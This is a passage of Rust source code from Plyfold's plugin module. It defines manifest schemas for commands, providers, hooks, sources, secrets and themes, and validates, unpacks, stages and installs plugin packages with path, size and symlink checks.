//! Local plugins: a folder with a `plugin.json` manifest that adds slash commands and model providers.
//!
//! A command is a prompt template, and a provider is a set of https URLs and the JSON fields to read from them. The
//! code a plugin may ship (transforms from schema 2, hooks from schema 3) runs in a sandbox with no network, files or
//! keys; a hook reaches Plyfold only through the permissions its plugin declares. See docs/plugins.md.
//!
//! A plugin lives in the user's plugin folder (trusted) or in a repository's `.plyfold/plugins` (trusted only once
//! the person approves that exact content).

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Component, Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};

use crate::themes::{self, MAX_THEMES, Theme, ThemeSpec};

/// The manifest schema this Plyfold understands
pub const SCHEMA: u32 = 7;
/// Files a plugin folder may hold, and their total size, so hashing and reading stay cheap
const MAX_FILES: usize = 200;
const MAX_BYTES: u64 = 4 * 1024 * 1024;
const MAX_MANIFEST: u64 = 256 * 1024;
const MAX_PROMPT: u64 = 64 * 1024;
const VARIABLES: [&str; 4] = ["args", "cwd", "branch", "profile"];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Scope {
    User,
    Repo,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case", tag = "kind", content = "reason")]
pub enum PluginState {
    Loaded,
    /// A user plugin with the same id is used instead
    Shadowed,
    /// A repository plugin whose content the person has not approved
    NeedsApproval,
    Invalid(String),
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PluginCommand {
    pub name: String,
    pub description: String,
    pub hint: Option<String>,
}

/// One plugin as found on disk
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct PluginInfo {
    /// The folder name, and the manifest id once it is read
    pub id: String,
    pub name: String,
    pub version: Option<String>,
    pub description: Option<String>,
    pub scope: Scope,
    /// The repository, for a repository plugin
    pub repo: Option<String>,
    pub dir: String,
    pub state: PluginState,
    /// Hash of every file in the folder; what an approval is for
    pub hash: String,
    pub commands: Vec<PluginCommand>,
    pub providers: Vec<Provider>,
    pub reports: Vec<ReportSpec>,
    /// What the plugin's hooks may do (schema 3): `git:read`, `checks:run`, `session:prompt`, `notify`
    pub permissions: Vec<String>,
    pub hooks: Vec<HookSpec>,
    /// Lists it reads to start a session from (schema 5)
    pub sources: Vec<SourceSpec>,
    /// Whether its hooks run (the Plugins screen can turn them off)
    pub hooks_enabled: bool,
    /// Values its hooks send to the hosts they may reach (schema 4), kept in the keychain
    pub secrets: Vec<SecretSpec>,
    /// How it reads an agent's context breakdown (schema 6)
    pub context: Vec<ContextSpec>,
    /// Color themes for the app (schema 7), checked and filled in; only a user plugin's are offered
    pub themes: Vec<Theme>,
}

/// How a plugin reads an agent's context breakdown (schema 6): Plyfold sends `command` to the agent in a turn kept out
/// of the transcript, and the transform turns the agent's answer into rows
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ContextSpec {
    /// The agents it reads, as profiles name them ("claude", "codex")
    pub agents: Vec<String>,
    /// What Plyfold sends, such as `/context`
    pub command: String,
    /// Path of the transform in the plugin folder
    pub transform: String,
}

/// What fills an agent's context window, as a context transform read it
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ContextBreakdown {
    pub rows: Vec<ContextRow>,
    /// Tokens in use and the window's size, when the agent's answer gave them
    pub used: Option<u64>,
    pub size: Option<u64>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ContextRow {
    /// A known kind of content ("system_prompt", "messages", ...), which the window names in its own language
    pub id: Option<String>,
    /// The agent's own name for the row, shown when the id is unknown
    pub name: String,
    /// `used`, `free` or `buffer`
    pub kind: String,
    pub tokens: u64,
}

/// A value a plugin needs, such as a webhook URL or a token, that the person enters on the Plugins screen. A hook writes
/// it as `{{secret:name}}` in a request and never reads it
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SecretSpec {
    pub name: String,
    pub label: String,
    /// Where to get it
    #[serde(default)]
    pub url: Option<String>,
}

/// When a hook runs
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum HookEvent {
    /// A session's turn ended without an error
    TurnEnd,
    /// A session's branch is about to be merged; the hook may return `{ block: "reason" }` to stop it
    BeforeMerge,
    SessionCreated,
    /// A comparison ended with a run taken and merged
    CompareEnd,
    /// A session started waiting for a permission (schema 5)
    PermissionRequest,
    /// A PR is about to be opened for the session's branch; the hook may return `{ title, body }` (schema 5)
    PrCreate,
    /// The Git pane asks how the session's branch stands elsewhere (CI, a tracker); the hook returns
    /// `{ state, label, url }` (schema 5)
    BranchStatus,
}

impl HookEvent {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::TurnEnd => "turn_end",
            Self::BeforeMerge => "before_merge",
            Self::SessionCreated => "session_created",
            Self::CompareEnd => "compare_end",
            Self::PermissionRequest => "permission_request",
            Self::PrCreate => "pr_create",
            Self::BranchStatus => "branch_status",
        }
    }

    /// The manifest schema that introduced the event
    pub fn since(self) -> u32 {
        match self {
            Self::TurnEnd | Self::BeforeMerge | Self::SessionCreated | Self::CompareEnd => 3,
            Self::PermissionRequest | Self::PrCreate | Self::BranchStatus => 5,
        }
    }
}

/// A hook a plugin declares (schema 3): a `.js` file in its folder with `function handle(event)`
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct HookSpec {
    pub on: HookEvent,
    pub script: String,
}

/// A list a plugin reads from a service (schema 5), such as a tracker's issues: a `.js` file in its folder with
/// `function handle(event)` that returns items to start a session from
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SourceSpec {
    pub id: String,
    pub name: String,
    pub script: String,
}

/// One item a source returned: what fills a new session's prompt
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct SourceItem {
    pub id: String,
    pub title: String,
    pub url: Option<String>,
    pub body: String,
}

/// The most items a source may return, and the longest title and body kept of each
pub const MAX_SOURCE_ITEMS: usize = 100;
const MAX_SOURCE_TITLE: usize = 200;
const MAX_SOURCE_BODY: usize = 16 * 1024;

/// What a source's handler returned, checked: `[{ id, title, url?, body? }]`
pub fn source_items(v: &Value) -> Result<Vec<SourceItem>, String> {
    let Some(rows) = v.as_array() else { return Err("the source did not return a list".into()) };
    let text = |row: &Value, k: &str| row.get(k).and_then(|x| x.as_str().map(str::to_string).or_else(|| x.as_u64().map(|n| n.to_string())));
    let clip = |t: &str, max: usize| {
        let t = t.trim();
        let mut end = t.len().min(max);
        while !t.is_char_boundary(end) {
            end -= 1;
        }
        t[..end].to_string()
    };
    let mut out = Vec::new();
    for (i, row) in rows.iter().take(MAX_SOURCE_ITEMS).enumerate() {
        let id = text(row, "id").filter(|x| !x.trim().is_empty()).ok_or(format!("item {i} has no id"))?;
        let title = text(row, "title").filter(|x| !x.trim().is_empty()).ok_or(format!("item {i} has no title"))?;
        let url = text(row, "url").filter(|u| u.starts_with("https://"));
        let body = text(row, "body").unwrap_or_default();
        out.push(SourceItem { id: clip(&id, 120), title: clip(&title, MAX_SOURCE_TITLE), url, body: clip(&body, MAX_SOURCE_BODY) });
    }
    Ok(out)
}

/// A verification report a plugin reads (schema 2): after a check whose command matches, its transform turns the
/// output and the named files into counts and failures
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReportSpec {
    pub id: String,
    pub name: String,
    /// Commands it reads, as typed or as their start ("cargo test" also matches "cargo test -p core")
    pub commands: Vec<String>,
    /// Files in the session's folder to pass along (a JUnit XML file, a JSON report), relative paths
    #[serde(default)]
    pub files: Vec<String>,
    /// Path of the transform in the plugin folder
    pub transform: String,
}

/// What a report transform found, kept with the check result
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CheckReport {
    /// The plugin's name for the report ("cargo test")
    pub name: String,
    pub passed: u32,
    pub failed: u32,
    pub skipped: u32,
    pub failures: Vec<ReportFailure>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ReportFailure {
    pub name: String,
    #[serde(default)]
    pub message: Option<String>,
    #[serde(default)]
    pub file: Option<String>,
    #[serde(default)]
    pub line: Option<u32>,
}

/// A model provider a plugin declares
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Provider {
    pub id: String,
    pub name: String,
    /// Path of an SVG icon inside the plugin folder
    #[serde(default)]
    pub icon: Option<String>,
    #[serde(default)]
    pub key: Option<KeyHint>,
    /// Base URL per API family: `anthropic` (Claude Code), `openai` (Codex and OpenCode)
    pub endpoints: BTreeMap<String, String>,
    #[serde(default)]
    pub models: Option<ModelsSpec>,
    #[serde(default)]
    pub usage: Option<UsageSpec>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct KeyHint {
    /// What a key starts with, shown as a placeholder
    #[serde(default)]
    pub prefix: Option<String>,
    /// Where to get a key
    #[serde(default)]
    pub url: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ModelsSpec {
    pub url: String,
    /// JSON Pointer to the array of models (with `id`, unless a transform reads the response)
    #[serde(default)]
    pub list: Option<String>,
    /// JSON Pointer to a model's id, inside one entry
    #[serde(default)]
    pub id: Option<String>,
    #[serde(default)]
    pub name: Option<String>,
    /// JSON Pointer to the array of effort levels a model accepts
    #[serde(default)]
    pub efforts: Option<String>,
    /// Path of a transform (schema 2) that turns the response into `[{ id, name?, efforts? }]`, instead of pointers
    #[serde(default)]
    pub transform: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct UsageSpec {
    pub url: String,
    #[serde(default)]
    pub plan: Option<String>,
    #[serde(default)]
    pub windows: Vec<UsageWindowSpec>,
    /// Path of a transform (schema 2) that turns the response into
    /// `{ plan?, windows: [{ minutes?, name?, used_percent, resets_at? }] }`, instead of pointers
    #[serde(default)]
    pub transform: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct UsageWindowSpec {
    pub minutes: Option<u64>,
    pub used_percent: String,
    #[serde(default)]
    pub resets_at: Option<String>,
    #[serde(default)]
    pub name: Option<String>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct Manifest {
    schema: u32,
    id: String,
    name: String,
    #[serde(default)]
    version: Option<String>,
    #[serde(default)]
    description: Option<String>,
    #[serde(default)]
    permissions: Vec<String>,
    #[serde(default)]
    commands: Vec<CommandSpec>,
    #[serde(default)]
    providers: Vec<Provider>,
    #[serde(default)]
    reports: Vec<ReportSpec>,
    #[serde(default)]
    hooks: Vec<HookSpec>,
    #[serde(default)]
    sources: Vec<SourceSpec>,
    #[serde(default)]
    secrets: Vec<SecretSpec>,
    #[serde(default)]
    context: Vec<ContextSpec>,
    #[serde(default)]
    themes: Vec<ThemeSpec>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct CommandSpec {
    name: String,
    #[serde(default)]
    description: String,
    #[serde(default)]
    hint: Option<String>,
    prompt: String,
}

/// A plugin folder as a key for its settings: the same folder gives the same key however its separators were written
pub fn dir_key(dir: &Path) -> String {
    dir.components().collect::<PathBuf>().display().to_string()
}

/// Approvals of repository plugins: (repository, plugin id, content hash)
#[derive(Debug, Default, Clone, Serialize, Deserialize)]
pub struct Approvals {
    #[serde(default)]
    pub approved: BTreeSet<(String, String, String)>,
    /// Plugin folders whose hooks are turned off
    #[serde(default)]
    pub hooks_off: BTreeSet<String>,
}

impl Approvals {
    pub fn load(path: &Path) -> Self {
        std::fs::read(path).ok().and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default()
    }

    pub fn save(&self, path: &Path) -> std::io::Result<()> {
        let tmp = path.with_extension("json.tmp");
        std::fs::write(&tmp, serde_json::to_vec_pretty(self).map_err(std::io::Error::other)?)?;
        std::fs::rename(tmp, path)
    }

    fn allows(&self, repo: &str, id: &str, hash: &str) -> bool {
        self.approved.contains(&(repo.to_string(), id.to_string(), hash.to_string()))
    }
}

/// The user's plugin folder
pub fn user_dir(state_dir: &Path) -> PathBuf {
    state_dir.join("plugins")
}

/// A repository's plugin folder
pub fn repo_dir(repo: &Path) -> PathBuf {
    repo.join(".plyfold").join("plugins")
}

/// Every plugin of the user and of these repositories, with its state
pub fn discover(state_dir: &Path, repos: &[String], approvals: &Approvals) -> Vec<PluginInfo> {
    let mut out = scan(&user_dir(state_dir), Scope::User, None, approvals);
    let user_ids: BTreeSet<String> = out.iter().filter(|p| p.state == PluginState::Loaded).map(|p| p.id.clone()).collect();
    let mut seen = BTreeSet::new();
    for repo in repos {
        if !seen.insert(repo.clone()) {
            continue;
        }
        for mut p in scan(&repo_dir(Path::new(repo)), Scope::Repo, Some(repo), approvals) {
            if user_ids.contains(&p.id) && !matches!(p.state, PluginState::Invalid(_)) {
                p.state = PluginState::Shadowed;
            }
            out.push(p);
        }
    }
    out
}

/// A package unpacked and checked, waiting to be installed
#[derive(Debug, Clone, Serialize)]
pub struct PackagePreview {
    pub token: String,
    pub plugin: PluginInfo,
    /// The version already installed under the same id ("" when it has none); None when it is new
    pub installed: Option<String>,
}

/// The file extension of a packaged plugin
pub const PACKAGE_EXT: &str = "plyfold-plugin";

/// Where packages are unpacked before they are installed
fn staging_dir(state_dir: &Path) -> PathBuf {
    state_dir.join("plugin-staging")
}

/// Unpack a `.plyfold-plugin` (a zip of one plugin folder) into a staging folder of its own and check it as a user
/// plugin. The plugin's files may sit at the top of the archive or inside one folder. Returns the staged folder,
/// named after the plugin id, and what it declares
pub fn stage_package(state_dir: &Path, package: &Path, token: &str) -> Result<(PathBuf, PluginInfo), String> {
    if !valid_name(token) {
        return Err("invalid staging token".into());
    }
    let meta = std::fs::metadata(package).map_err(|e| format!("{}: {e}", package.display()))?;
    // A zip of at most MAX_BYTES of content cannot be much larger than that
    if meta.len() > 2 * MAX_BYTES {
        return Err(format!("the package is larger than {} MB", 2 * MAX_BYTES / 1024 / 1024));
    }
    let file = std::fs::File::open(package).map_err(|e| e.to_string())?;
    let mut zip = zip::ZipArchive::new(file).map_err(|e| format!("not a plugin package: {e}"))?;
    let root = staging_dir(state_dir).join(token);
    let _ = std::fs::remove_dir_all(&root);
    let unpacked = root.join("unpacked");
    std::fs::create_dir_all(&unpacked).map_err(|e| e.to_string())?;
    let result = unpack(&mut zip, &unpacked).and_then(|()| {
        let top = package_top(&unpacked)?;
        let manifest: serde_json::Value = serde_json::from_str(&read_inside(&top, "plugin.json", MAX_MANIFEST)?).map_err(|e| format!("plugin.json: {e}"))?;
        let id = manifest.get("id").and_then(|v| v.as_str()).unwrap_or_default().to_string();
        if !valid_name(&id) {
            return Err("plugin.json: `id` must be lowercase letters, digits and dashes".into());
        }
        // Kept apart from the unpack folder, so no id can collide with it
        let staged = root.join("ready").join(&id);
        std::fs::create_dir_all(root.join("ready")).map_err(|e| e.to_string())?;
        std::fs::rename(&top, &staged).map_err(|e| e.to_string())?;
        let info = load(&staged, Scope::User, None, &Approvals::default());
        match &info.state {
            PluginState::Loaded => Ok((staged, info)),
            PluginState::Invalid(reason) => Err(reason.clone()),
            other => Err(format!("unexpected state {other:?}")),
        }
    });
    if result.is_err() {
        let _ = std::fs::remove_dir_all(&root);
    }
    result
}

fn unpack(zip: &mut zip::ZipArchive<std::fs::File>, into: &Path) -> Result<(), String> {
    use std::io::Read;
    let mut files = 0usize;
    let mut total = 0u64;
    for i in 0..zip.len() {
        let mut entry = zip.by_index(i).map_err(|e| e.to_string())?;
        // Names that would leave the folder, and links, are refused outright
        let shown = entry.name().map(|n| n.into_owned()).unwrap_or_default();
        let rel = entry.enclosed_name().ok_or_else(|| format!("unsafe path in the package: {shown}"))?;
        if entry.is_symlink() {
            return Err(format!("the package contains a link: {shown}"));
        }
        let out = into.join(&rel);
        if entry.is_dir() {
            std::fs::create_dir_all(&out).map_err(|e| e.to_string())?;
            continue;
        }
        // Archive tool litter is skipped rather than counted
        let name = rel.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
        if name == ".DS_Store" || rel.components().any(|c| c.as_os_str() == "__MACOSX") {
            continue;
        }
        files += 1;
        if files > MAX_FILES {
            return Err(format!("the package has more than {MAX_FILES} files"));
        }
        if let Some(parent) = out.parent() {
            std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        // Read at most what is left of the budget, whatever size the entry claims
        let left = MAX_BYTES - total;
        let mut data = Vec::new();
        (&mut entry).take(left + 1).read_to_end(&mut data).map_err(|e| e.to_string())?;
        total += data.len() as u64;
        if total > MAX_BYTES {
            return Err(format!("the package unpacks to more than {} MB", MAX_BYTES / 1024 / 1024));
        }
        std::fs::write(&out, data).map_err(|e| e.to_string())?;
    }
    Ok(())
}

/// The folder holding plugin.json: the top of the archive, or its only folder
fn package_top(unpacked: &Path) -> Result<PathBuf, String> {
    if unpacked.join("plugin.json").is_file() {
        return Ok(unpacked.to_path_buf());
    }
    let entries: Vec<PathBuf> = std::fs::read_dir(unpacked).map_err(|e| e.to_string())?.flatten().map(|e| e.path()).collect();
    match entries.as_slice() {
        [only] if only.is_dir() && only.join("plugin.json").is_file() => Ok(only.clone()),
        _ => Err("the package has no plugin.json at its top or in its only folder".into()),
    }
}

/// Move a staged plugin into the user's plugin folder, replacing an installed one with the same id
pub fn install_staged(state_dir: &Path, staged: &Path) -> Result<PathBuf, String> {
    let id = staged.file_name().ok_or("bad staging folder")?.to_owned();
    let dir = user_dir(state_dir);
    std::fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    let target = dir.join(&id);
    let root = staged.parent().and_then(Path::parent).ok_or("bad staging folder")?;
    if target.exists() {
        // Move the old copy aside first, so a failed move leaves one of them in place
        let old = root.join("replaced");
        let _ = std::fs::remove_dir_all(&old);
        std::fs::rename(&target, &old).map_err(|e| e.to_string())?;
        if let Err(e) = std::fs::rename(staged, &target) {
            let _ = std::fs::rename(&old, &target);
            return Err(e.to_string());
        }
    } else {
        std::fs::rename(staged, &target).map_err(|e| e.to_string())?;
    }
    let _ = std::fs::remove_dir_all(root);
    Ok(target)
}

/// Drop a staged package that was not installed
pub fn discard_staged(state_dir: &Path, token: &str) {
    if valid_name(token) {
        let _ = std::fs::remove_dir_all(staging_dir(state_dir).join(token));
    }
}

fn scan(dir: &Path, scope: Scope, repo: Option<&str>, approvals: &Approvals) -> Vec<PluginInfo> {
    let Ok(entries) = std::fs::read_dir(dir) else { return Vec::new() };
    let mut dirs: Vec<PathBuf> = entries.flatten().map(|e| e.path()).filter(|p| p.is_dir()).collect();
    dirs.sort();
    dirs.iter().map(|d| load(d, scope, repo, approvals)).collect()
}

fn load(dir: &Path, scope: Scope, repo: Option<&str>, approvals: &Approvals) -> PluginInfo {
    let folder = dir.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let mut info = PluginInfo {
        id: folder.clone(),
        name: folder.clone(),
        version: None,
        description: None,
        scope,
        repo: repo.map(str::to_string),
        dir: dir.display().to_string(),
        state: PluginState::Loaded,
        hash: String::new(),
        commands: Vec::new(),
        providers: Vec::new(),
        reports: Vec::new(),
        permissions: Vec::new(),
        hooks: Vec::new(),
        sources: Vec::new(),
        hooks_enabled: !approvals.hooks_off.contains(&dir_key(dir)),
        secrets: Vec::new(),
        context: Vec::new(),
        themes: Vec::new(),
    };
    match read(dir, &folder) {
        Ok((manifest, themes, hash)) => {
            info.id = manifest.id;
            info.name = manifest.name;
            info.version = manifest.version;
            info.description = manifest.description;
            info.hash = hash;
            info.commands = manifest.commands.into_iter().map(|c| PluginCommand { name: c.name, description: c.description, hint: c.hint }).collect();
            info.providers = manifest.providers;
            info.reports = manifest.reports;
            info.permissions = manifest.permissions;
            info.hooks = manifest.hooks;
            info.sources = manifest.sources;
            info.secrets = manifest.secrets;
            info.context = manifest.context;
            info.themes = themes;
            if let (Scope::Repo, Some(repo)) = (scope, repo)
                && !approvals.allows(repo, &info.id, &info.hash)
            {
                info.state = PluginState::NeedsApproval;
            }
        }
        Err(reason) => info.state = PluginState::Invalid(reason),
    }
    info
}

/// The manifest, checked, its themes with every color filled in, and the hash of the folder
fn read(dir: &Path, folder: &str) -> Result<(Manifest, Vec<Theme>, String), String> {
    let manifest_path = dir.join("plugin.json");
    let meta = std::fs::symlink_metadata(&manifest_path).map_err(|_| "plugin.json is missing".to_string())?;
    if !meta.is_file() || meta.len() > MAX_MANIFEST {
        return Err("plugin.json is not a regular file of at most 256 KB".into());
    }
    let bytes = std::fs::read(&manifest_path).map_err(|e| e.to_string())?;
    // The schema first, so a newer plugin is refused for that reason rather than for fields this version lacks
    let raw: Value = serde_json::from_slice(&bytes).map_err(|e| format!("plugin.json: {e}"))?;
    let schema = raw.get("schema").and_then(Value::as_u64).ok_or("plugin.json has no schema number")?;
    if schema > u64::from(SCHEMA) {
        return Err(format!("schema {schema} needs a newer Plyfold (this one reads {SCHEMA})"));
    }
    let mut m: Manifest = serde_json::from_value(raw).map_err(|e| format!("plugin.json: {e}"))?;
    if m.schema == 0 {
        return Err("schema 0 is not supported".into());
    }
    // Transforms came with schema 2: a schema 1 plugin that names one is a mistake, not something to ignore
    let transforms = m
        .providers
        .iter()
        .flat_map(|p| [p.models.as_ref().and_then(|x| x.transform.as_ref()), p.usage.as_ref().and_then(|x| x.transform.as_ref())])
        .flatten()
        .count();
    if m.schema < 2 && (transforms > 0 || !m.reports.is_empty()) {
        return Err("transforms and reports need schema 2".into());
    }
    if !valid_name(&m.id) {
        return Err(format!("id \"{}\": use lowercase letters, digits and hyphens", m.id));
    }
    if m.id != folder {
        return Err(format!("id \"{}\" differs from the folder name \"{folder}\"", m.id));
    }
    if m.name.trim().is_empty() || m.name.chars().count() > 80 {
        return Err("name must be 1 to 80 characters".into());
    }
    // Hooks and the permissions they use came with schema 3
    if m.schema < 3 && !m.hooks.is_empty() {
        return Err("hooks need schema 3".into());
    }
    if m.schema < 3 && !m.permissions.is_empty() {
        return Err(format!("permissions need schema 3 (this plugin has schema {})", m.schema));
    }
    let mut permissions = BTreeSet::new();
    for p in &m.permissions {
        if p.starts_with(plyfold_workflow::NETWORK) {
            if m.schema < 4 {
                return Err(format!("network permissions need schema 4 (this plugin has schema {})", m.schema));
            }
            if plyfold_workflow::network_host(p).is_none() {
                return Err(format!("permission \"{p}\": name one public host in lowercase, without a scheme, port, path or wildcard"));
            }
        } else if !plyfold_workflow::PERMISSIONS.contains(&p.as_str()) {
            return Err(format!("permission \"{p}\" is not one of {} or network:<host>", plyfold_workflow::PERMISSIONS.join(", ")));
        }
        if !permissions.insert(p.clone()) {
            return Err(format!("permission \"{p}\" is declared twice"));
        }
    }
    if !m.permissions.is_empty() && m.hooks.is_empty() && m.sources.is_empty() {
        return Err("permissions are for hooks and sources, and this plugin declares neither".into());
    }
    if m.schema < 5 && !m.sources.is_empty() {
        return Err(format!("sources need schema 5 (this plugin has schema {})", m.schema));
    }
    if m.sources.len() > 8 {
        return Err("at most 8 sources".into());
    }
    let mut source_ids = BTreeSet::new();
    for src in &m.sources {
        if !valid_name(&src.id) {
            return Err(format!("source \"{}\": use lowercase letters, digits and hyphens", src.id));
        }
        if !source_ids.insert(src.id.clone()) {
            return Err(format!("source \"{}\" is declared twice", src.id));
        }
        if src.name.trim().is_empty() || src.name.chars().count() > 80 {
            return Err(format!("source \"{}\": name must be 1 to 80 characters", src.id));
        }
        check_hook_script(dir, &src.script).map_err(|e| format!("source \"{}\": {e}", src.id))?;
    }
    if m.schema < 4 && !m.secrets.is_empty() {
        return Err("secrets need schema 4".into());
    }
    if !m.secrets.is_empty() && !m.permissions.iter().any(|p| p.starts_with(plyfold_workflow::NETWORK)) {
        return Err("secrets are sent to network hosts, and this plugin declares none".into());
    }
    let mut secret_names = BTreeSet::new();
    for sec in &m.secrets {
        if !valid_secret_name(&sec.name) {
            return Err(format!("secret \"{}\": use lowercase letters, digits and underscores", sec.name));
        }
        if !secret_names.insert(sec.name.clone()) {
            return Err(format!("secret \"{}\" is declared twice", sec.name));
        }
        if sec.label.trim().is_empty() || sec.label.chars().count() > 80 {
            return Err(format!("secret \"{}\": label must be 1 to 80 characters", sec.name));
        }
        if let Some(url) = &sec.url {
            check_url(url).map_err(|e| format!("secret \"{}\": {e}", sec.name))?;
        }
    }
    if m.secrets.len() > 16 {
        return Err("at most 16 secrets".into());
    }
    for h in &m.hooks {
        if m.schema < h.on.since() {
            return Err(format!("the {} hook needs schema {} (this plugin has schema {})", h.on.as_str(), h.on.since(), m.schema));
        }
        check_hook_script(dir, &h.script).map_err(|e| format!("hook \"{}\": {e}", h.on.as_str()))?;
    }
    let mut names = BTreeSet::new();
    for c in &m.commands {
        if !valid_name(&c.name) {
            return Err(format!("command \"{}\": use lowercase letters, digits and hyphens", c.name));
        }
        if !names.insert(c.name.clone()) {
            return Err(format!("command \"{}\" is declared twice", c.name));
        }
        let text = read_inside(dir, &c.prompt, MAX_PROMPT).map_err(|e| format!("command \"{}\": {e}", c.name))?;
        check_template(&text).map_err(|e| format!("command \"{}\": {e}", c.name))?;
    }
    let mut provider_ids = BTreeSet::new();
    for p in &m.providers {
        check_provider(dir, p).map_err(|e| format!("provider \"{}\": {e}", p.id))?;
        if !provider_ids.insert(p.id.clone()) {
            return Err(format!("provider \"{}\" is declared twice", p.id));
        }
    }
    if m.schema < 6 && !m.context.is_empty() {
        return Err(format!("context needs schema 6 (this plugin has schema {})", m.schema));
    }
    if m.context.len() > 8 {
        return Err("at most 8 context readers".into());
    }
    for (i, c) in m.context.iter().enumerate() {
        check_context(dir, c).map_err(|e| format!("context {}: {e}", i + 1))?;
    }
    if m.schema < 7 && !m.themes.is_empty() {
        return Err(format!("themes need schema 7 (this plugin has schema {})", m.schema));
    }
    if m.themes.len() > MAX_THEMES {
        return Err(format!("at most {MAX_THEMES} themes"));
    }
    let mut themes: Vec<Theme> = Vec::new();
    for spec in std::mem::take(&mut m.themes) {
        let id = spec.id.clone();
        let theme = themes::resolve(spec).map_err(|e| format!("theme \"{id}\": {e}"))?;
        if themes.iter().any(|t| t.id == theme.id) {
            return Err(format!("theme \"{id}\" is declared twice"));
        }
        themes.push(theme);
    }
    let mut report_ids = BTreeSet::new();
    for rep in &m.reports {
        check_report(dir, rep).map_err(|e| format!("report \"{}\": {e}", rep.id))?;
        if !report_ids.insert(rep.id.clone()) {
            return Err(format!("report \"{}\" is declared twice", rep.id));
        }
    }
    let hash = folder_hash(dir)?;
    Ok((m, themes, hash))
}

/// A secret's name: what goes between `{{secret:` and `}}`
pub fn valid_secret_name(name: &str) -> bool {
    (1..=40).contains(&name.len()) && name.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_') && !name.starts_with('_')
}

fn check_provider(dir: &Path, p: &Provider) -> Result<(), String> {
    if !valid_name(&p.id) {
        return Err("id: use lowercase letters, digits and hyphens".into());
    }
    if p.name.trim().is_empty() || p.name.chars().count() > 80 {
        return Err("name must be 1 to 80 characters".into());
    }
    if p.endpoints.is_empty() {
        return Err("endpoints needs at least one of anthropic and openai".into());
    }
    for (family, url) in &p.endpoints {
        if !matches!(family.as_str(), "anthropic" | "openai") {
            return Err(format!("endpoints: unknown API family \"{family}\" (use anthropic or openai)"));
        }
        check_url(url)?;
    }
    if let Some(icon) = &p.icon {
        if !icon.ends_with(".svg") {
            return Err("icon must be an .svg file".into());
        }
        read_inside(dir, icon, 64 * 1024)?;
    }
    if let Some(url) = p.key.as_ref().and_then(|k| k.url.as_ref()) {
        check_url(url)?;
    }
    if let Some(m) = &p.models {
        check_url(&m.url)?;
        match &m.transform {
            Some(t) => check_transform(dir, t).map_err(|e| format!("models.transform: {e}"))?,
            None if m.list.is_none() || m.id.is_none() => return Err("models needs list and id, or a transform".into()),
            None => {}
        }
        for ptr in [m.list.as_ref(), m.id.as_ref(), m.name.as_ref(), m.efforts.as_ref()].into_iter().flatten() {
            check_pointer(ptr)?;
        }
    }
    if let Some(u) = &p.usage {
        check_url(&u.url)?;
        match &u.transform {
            Some(t) => check_transform(dir, t).map_err(|e| format!("usage.transform: {e}"))?,
            None if u.windows.is_empty() => return Err("usage needs 1 to 8 windows, or a transform".into()),
            None => {}
        }
        if u.windows.len() > 8 {
            return Err("usage.windows needs 1 to 8 windows".into());
        }
        for ptr in u.plan.iter().chain(u.windows.iter().flat_map(|w| std::iter::once(&w.used_percent).chain(w.resets_at.iter()))) {
            check_pointer(ptr)?;
        }
    }
    Ok(())
}

fn check_report(dir: &Path, rep: &ReportSpec) -> Result<(), String> {
    if !valid_name(&rep.id) {
        return Err("id: use lowercase letters, digits and hyphens".into());
    }
    if rep.name.trim().is_empty() || rep.name.chars().count() > 80 {
        return Err("name must be 1 to 80 characters".into());
    }
    if rep.commands.is_empty() || rep.commands.len() > 8 || rep.commands.iter().any(|c| c.trim().is_empty() || c.len() > 200) {
        return Err("commands needs 1 to 8 commands of at most 200 characters".into());
    }
    if rep.files.len() > 8 {
        return Err("files lists at most 8 files".into());
    }
    for f in &rep.files {
        if f.is_empty() || Path::new(f).components().any(|c| !matches!(c, Component::Normal(_))) {
            return Err(format!("{f}: use a relative path inside the session's folder"));
        }
    }
    check_transform(dir, &rep.transform).map_err(|e| format!("transform: {e}"))
}

fn check_context(dir: &Path, c: &ContextSpec) -> Result<(), String> {
    if c.agents.is_empty() || c.agents.len() > 8 || c.agents.iter().any(|a| !valid_name(a)) {
